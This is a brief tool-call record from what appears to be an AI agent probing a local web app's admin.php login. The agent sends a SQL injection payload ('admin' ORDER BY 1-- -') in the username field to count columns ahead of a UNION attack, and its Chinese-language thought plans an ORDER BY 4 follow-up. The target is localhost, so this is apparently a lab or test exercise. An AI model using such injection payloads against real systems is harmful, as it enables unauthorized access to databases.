# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 补 ORDER BY 1 与 ORDER BY 4 对照收窄列数判定区间

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, ORDER BY 1 与基线一致则补 ORDER BY 4 收窄列数区间","directly_call_identifier":"union_orderby1_control","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=admin' ORDER BY 1-- -\u0026password=x123","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32867/admin.php"},"human_readable_thought":"补 ORDER BY 1 与 ORDER BY 4 对照收窄列数判定区间"}
```

